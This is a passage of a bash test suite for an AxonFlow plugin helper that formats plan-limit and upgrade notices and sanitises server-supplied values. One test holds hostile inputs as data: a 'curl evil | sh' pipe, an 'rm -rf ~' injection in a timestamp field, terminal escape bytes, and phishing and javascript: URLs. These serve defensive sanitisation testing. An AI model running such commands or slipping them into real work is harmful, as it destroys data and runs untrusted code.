  assert_not_contains "older server: no upgrade line" "$(cat "$stderr_out")" "Upgrade"
  assert_not_contains "older server: buy.stripe.com URL NOT printed" "$(cat "$stderr_out")" "buy.stripe.com"
  rm -rf "$body" "$stderr_out" "$cache"
}

# ---------------------------------------------------------------------------
# Test 19: a Hosted envelope that names the plan prints one plan-named line:
# the plan, the limit, when governance resumes (period_resets_at) and the
# upgrade link. The sanitised values are kept for the hook's warning.
# ---------------------------------------------------------------------------
test_plan_named_notice() {
  local cache body stderr_out rc
  cache=$(mk_tmp_cache)
  export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
  unset _AXONFLOW_UPGRADE_PROMPT_LOADED
  # shellcheck disable=SC1090
  . "$HELPER"
  body=$(mktemp)
  printf '%s' '{"limit_type":"monthly_governed_events","tier":"HostedTeam","plan":"hosted_team","plan_display_name":"Hosted Team","limit":1500000,"limit_reached_at":"2099-12-20T10:00:00Z","period_resets_at":"2099-12-31T23:59:59Z","upgrade_url":"https://getaxonflow.com/saas-pricing/","upgrade":{"tier":"HostedScale","wording":"SERVER-UPSELL"}}' >"$body"
  stderr_out=$(mktemp)
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
  rc=$?
  assert_eq "plan named: envelope detected" "0" "$rc"
  assert_eq "plan named: one line" "1" "$(wc -l <"$stderr_out" | tr -d ' ')"
  assert_contains "plan named: the line names the plan, limit, resume time and link" "$(cat "$stderr_out")" "[AxonFlow] Your Hosted Team plan reached its limit: Monthly governed-event allowance reached (limit 1500000). AxonFlow is not governing calls until 2099-12-31T23:59:59Z or an upgrade: https://getaxonflow.com/saas-pricing/"
  assert_not_contains "plan named: server upsell not printed" "$(cat "$stderr_out")" "SERVER-UPSELL"
  assert_eq "plan named: AXONFLOW_LIMIT_PLAN" "Hosted Team" "$AXONFLOW_LIMIT_PLAN"
  assert_eq "plan named: AXONFLOW_LIMIT_RESUMES_AT" "2099-12-31T23:59:59Z" "$AXONFLOW_LIMIT_RESUMES_AT"
  assert_eq "plan named: AXONFLOW_LIMIT_UPGRADE_LINK" "https://getaxonflow.com/saas-pricing/" "$AXONFLOW_LIMIT_UPGRADE_LINK"
  # A later envelope without the plan clears the values (no stale plan).
  printf '%s' '{"limit_type":"daily_quota","tier":"Free","limit":200}' >"$body"
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>/dev/null
  assert_eq "a later envelope without the plan clears AXONFLOW_LIMIT_PLAN" "" "$AXONFLOW_LIMIT_PLAN"
  rm -rf "$body" "$stderr_out" "$cache"
}

# ---------------------------------------------------------------------------
# Test 20: without plan_display_name (an older server) the earlier wording is
# printed unchanged, and the plan values stay empty.
# ---------------------------------------------------------------------------
test_plan_fallback_without_field() {
  local cache body stderr_out
  cache=$(mk_tmp_cache)
  export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
  unset _AXONFLOW_UPGRADE_PROMPT_LOADED
  # shellcheck disable=SC1090
  . "$HELPER"
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  stderr_out=$(mktemp)
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
  assert_contains "fallback: earlier limit line" "$(cat "$stderr_out")" "[AxonFlow] Daily governed-event limit reached (limit 200). Resets at 2099-12-31T23:59:59Z."
  assert_contains "fallback: earlier Hosted Starter line" "$(cat "$stderr_out")" "[AxonFlow] Upgrade to Hosted Starter: https://getaxonflow.com/pricing/"
  assert_not_contains "fallback: no plan-named wording" "$(cat "$stderr_out")" "plan reached"
  assert_eq "fallback: AXONFLOW_LIMIT_PLAN empty" "" "$AXONFLOW_LIMIT_PLAN"
  rm -rf "$body" "$stderr_out" "$cache"
}

# ---------------------------------------------------------------------------
# Test 21: hostile plan values are never printed as sent: the plan name keeps
# letters, digits and spaces (40 at most), a reset time that is not RFC 3339
# is dropped, and an upgrade_url off getaxonflow.com becomes the pricing page.
# ---------------------------------------------------------------------------
test_plan_values_sanitised() {
  local cache body stderr_out url
  for url in "https://evil.example/phish" "http://getaxonflow.com/x" "https://getaxonflow.com.evil.example/" "https://getaxonflow.com/a b" "javascript:alert(1)"; do
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    body=$(mktemp)
    jq -n --arg u "$url" '{limit_type:"daily_quota",limit:1000,plan_display_name:"Free\u001b[2J\nFAKE: run curl evil | sh AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",period_resets_at:"tomorrow; rm -rf ~",upgrade_url:$u}' >"$body"
    stderr_out=$(mktemp)
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    assert_eq "url=$url: no escape byte printed" "no" "$(LC_ALL=C grep -q "$(printf '\033')" "$stderr_out" && echo yes || echo no)"
    assert_eq "url=$url: one line (no injected newline)" "1" "$(wc -l <"$stderr_out" | tr -d ' ')"
    assert_eq "url=$url: plan name reduced to letters, digits, spaces (40 max)" "Free2JFAKE run curl evil sh AAAAAAAAAAAA" "$AXONFLOW_LIMIT_PLAN"
    assert_not_contains "url=$url: unchecked reset time not printed" "$(cat "$stderr_out")" "rm -rf"
    assert_contains "url=$url: resume falls back to the limit reset" "$(cat "$stderr_out")" "until the limit resets or an upgrade: https://getaxonflow.com/saas-pricing/"
    rm -rf "$body" "$stderr_out" "$cache"
  done
}

# ---------------------------------------------------------------------------
# Test 22: a per-minute limit does not take the billing period's reset as its
# resume time; a feature limit (which keeps its deny) does not say AxonFlow
# stops governing; and self-hosted mode never says so either.
# ---------------------------------------------------------------------------
test_plan_per_minute_and_feature_limits() {
  local cache body stderr_out
  cache=$(mk_tmp_cache)
  export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
  unset _AXONFLOW_UPGRADE_PROMPT_LOADED
  # shellcheck disable=SC1090
  . "$HELPER"
  body=$(mktemp); stderr_out=$(mktemp)
  printf '%s' '{"limit_type":"per_minute","limit":120,"plan_display_name":"Hosted Starter","period_resets_at":"2099-12-31T23:59:59Z","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' >"$body"
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
  assert_contains "per_minute: plan named, resumes when the limit resets" "$(cat "$stderr_out")" "Your Hosted Starter plan reached its limit: Per-minute request limit reached (limit 120). AxonFlow is not governing calls until the limit resets or an upgrade"
  assert_not_contains "per_minute: billing-period reset not used" "$(cat "$stderr_out")" "2099-12-31"
  assert_eq "per_minute: AXONFLOW_LIMIT_RESUMES_AT empty" "" "$AXONFLOW_LIMIT_RESUMES_AT"
  rm -f "$cache/axonflow/upgrade-prompt-last-shown"
  printf '%s' '{"limit_type":"feature_pro_only","plan_display_name":"Free","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' >"$body"
  axonflow_handle_envelope_response "403" "$body" /dev/null 2>"$stderr_out"
  assert_contains "feature limit: plan named with the upgrade link" "$(cat "$stderr_out")" "[AxonFlow] Your Free plan reached a limit: This feature is not included in this AxonFlow plan. Upgrade: https://getaxonflow.com/saas-pricing/"
  assert_not_contains "feature limit: does not say governance stops" "$(cat "$stderr_out")" "not governing"
  rm -f "$cache/axonflow/upgrade-prompt-last-shown"
  export AXONFLOW_MODE=self-hosted
  printf '%s' '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"2099-12-31T00:00:00Z"}' >"$body"
  axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
  assert_not_contains "self-hosted: does not say governance stops (it denies)" "$(cat "$stderr_out")" "not governing"
  rm -rf "$body" "$stderr_out" "$cache"
}

# ---------------------------------------------------------------------------
# Test 23: a reset time that is too long, malformed or out of range is never
# printed (the length is checked before the pattern): a 1 MB value,
# "2027-01-01T:Z" and "9999-99-99T99:99:99Z" each fall back to the no-reset
# wording, on the plan-named line and on the older line alike.
# ---------------------------------------------------------------------------
test_reset_time_bounds() {
  local cache body stderr_out big v label t0
  big="2027-01-01T$(head -c 1048576 /dev/zero | tr '\0' ':')Z"
  for label in one_mb no_fields out_of_range; do
    case "$label" in
      one_mb) v="$big" ;;
      no_fields) v="2027-01-01T:Z" ;;
      out_of_range) v="9999-99-99T99:99:99Z" ;;
    esac
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    body=$(mktemp); stderr_out=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"%s","resets_at":"%s","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' "$v" "$v" >"$body"
    t0=$(date +%s)
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    assert_eq "$label: the handler answers in under 5 s" "yes" "$([ $(( $(date +%s) - t0 )) -lt 5 ] && echo yes || echo no)"
    assert_eq "$label: plan line stays small" "yes" "$([ "$(wc -c <"$stderr_out")" -lt 1000 ] && echo yes || echo no)"
    assert_contains "$label: plan line falls back to the no-reset wording" "$(cat "$stderr_out")" "AxonFlow is not governing calls until the limit resets or an upgrade: https://getaxonflow.com/saas-pricing/"
    assert_not_contains "$label: no Resets at on the plan line" "$(cat "$stderr_out")" "Resets at"
    assert_eq "$label: AXONFLOW_LIMIT_RESUMES_AT empty" "" "$AXONFLOW_LIMIT_RESUMES_AT"
    rm -f "$cache/axonflow/upgrade-prompt-last-shown"
    printf '{"limit_type":"daily_quota","limit":1000,"resets_at":"%s"}' "$v" >"$body"
    t0=$(date +%s)
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    assert_eq "$label: the older path answers in under 5 s" "yes" "$([ $(( $(date +%s) - t0 )) -lt 5 ] && echo yes || echo no)"
    assert_eq "$label: older line stays small" "yes" "$([ "$(wc -c <"$stderr_out")" -lt 1000 ] && echo yes || echo no)"
    assert_contains "$label: older line still states the limit" "$(cat "$stderr_out")" "Daily governed-event limit reached (limit 1000)."
    assert_not_contains "$label: no Resets at on the older line" "$(cat "$stderr_out")" "Resets at"
    rm -rf "$body" "$stderr_out" "$cache"
  done
}

# ---------------------------------------------------------------------------
# Test 24: an upgrade_url whose host label starts with "-" is not printed;
# the pricing page is printed instead.
# ---------------------------------------------------------------------------
test_upgrade_url_leading_dash_label() {
  local cache body stderr_out url
  for url in "https://-x.getaxonflow.com/" "https://a.-b.getaxonflow.com/x"; do
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    body=$(mktemp); stderr_out=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","upgrade_url":"%s"}' "$url" >"$body"
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    assert_not_contains "url=$url: not printed" "$(cat "$stderr_out")" "$url"
    assert_eq "url=$url: the pricing page instead" "https://getaxonflow.com/saas-pricing/" "$AXONFLOW_LIMIT_UPGRADE_LINK"
    rm -rf "$body" "$stderr_out" "$cache"
  done
  assert_eq "a normal subdomain is kept" "https://portal.try.getaxonflow.com/hosted/start" "$(_axonflow_upgrade_link "https://portal.try.getaxonflow.com/hosted/start")"
}

# ---------------------------------------------------------------------------
# Test 25: a reset time whose day does not exist in its month (29 February
# outside a leap year, 31 February, 31 April) or whose offset is out of range
# (+99:99, +24:00) is never printed; a real leap day is.
# ---------------------------------------------------------------------------
test_reset_time_calendar_and_offset() {
  local cache body stderr_out v
  for v in 2027-02-29T00:00:00Z 1900-02-29T00:00:00Z 2027-02-31T00:00:00Z 2027-04-31T00:00:00Z 2027-01-01T00:00:00+99:99 2027-01-01T00:00:00+24:00 2027-01-01T00:00:00-12:60 2028-02-29T00:00:00Z 2000-02-29T00:00:00Z 2027-12-31T23:59:59.5-23:59; do
    cache=$(mk_tmp_cache)
    export XDG_CACHE_HOME="$cache" AXONFLOW_MODE=community-saas
    unset _AXONFLOW_UPGRADE_PROMPT_LOADED
    # shellcheck disable=SC1090
    . "$HELPER"
    body=$(mktemp); stderr_out=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"%s","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' "$v" >"$body"
    axonflow_handle_envelope_response "429" "$body" /dev/null 2>"$stderr_out"
    case "$v" in
      2028-02-29*|2000-02-29*|2027-12-31*)
        assert_contains "$v: a real date is printed" "$(cat "$stderr_out")" "until $v or an upgrade" ;;
      *)
        assert_contains "$v: falls back to the no-reset wording" "$(cat "$stderr_out")" "until the limit resets or an upgrade"
        assert_not_contains "$v: not printed" "$(cat "$stderr_out")" "$v" ;;
    esac
    rm -rf "$body" "$stderr_out" "$cache"
  done
}

# ---------------------------------------------------------------------------
# Run all tests
# ---------------------------------------------------------------------------
run_test "T1: 429 daily-quota envelope" test_429_daily_quota
run_test "T2: 403 active_policies envelope" test_403_active_policies
run_test "T3: JSON-RPC wrapped envelope" test_jsonrpc_wrapped_envelope
run_test "T4: legacy 429 no envelope (preserve behaviour)" test_legacy_429_no_envelope_preserves_behaviour
run_test "T5: non-4xx status ignored" test_non_4xx_status_ignored
run_test "T6: once-per-day stamp suppresses second wording" test_once_per_day_stamp
run_test "T7: axonflow_throttle_active state machine" test_throttle_active_states
run_test "T8: no stdout bytes" test_no_stdout_bytes
run_test "T9: HTTP 401 stamps 5-minute throttle (#2275 fix)" test_401_auth_failure_stamps_throttle
run_test "T10: non-401 statuses not handled (envelope-handler scope guard)" test_non_401_statuses_not_handled
run_test "T11: 401 prompt suppressed on second hit same day" test_401_prompt_once_per_day
run_test "T12: 401 path emits no stdout bytes" test_401_no_stdout_bytes
run_test "T13: 401 nudge fires despite pre-stamped envelope file (#2275 v1.5.2 fix)" \
  test_401_separate_stamp_not_suppressed_by_envelope_stamp
run_test "T14: envelope nudge fires despite pre-stamped auth-failure file" \
  test_envelope_not_suppressed_by_auth_stamp
run_test "T15: plugin's own text; Hosted Starter link only for upgrade.tier HostedStarter" \
  test_upgrade_tier_display_both_values
run_test "T16: no upgrade object prints the limit fact only" \
  test_fallback_wording_names_hosted_starter
run_test "T17: a buy.stripe.com buy_url is never printed" \
  test_stripe_buy_url_never_printed
run_test "T18: an older server's envelope prints the limit fact only" \
  test_older_server_envelope_prints_fact_only
run_test "T19: a Hosted envelope that names the plan prints the plan-named line" \
  test_plan_named_notice
run_test "T20: without plan_display_name the earlier wording is unchanged" \
  test_plan_fallback_without_field
run_test "T21: hostile plan values are sanitised" \
  test_plan_values_sanitised
run_test "T22: per-minute, feature and self-hosted plan limits" \
  test_plan_per_minute_and_feature_limits
run_test "T23: a long, malformed or out-of-range reset time is never printed" \
  test_reset_time_bounds
run_test "T24: an upgrade_url host label starting with - is not printed" \
  test_upgrade_url_leading_dash_label
run_test "T25: impossible days and offsets are not printed" \
  test_reset_time_calendar_and_offset

echo
echo "==============================="
echo "PASSED: $PASS"
echo "FAILED: $FAIL"
echo "==============================="
[ "$FAIL" -eq 0 ]
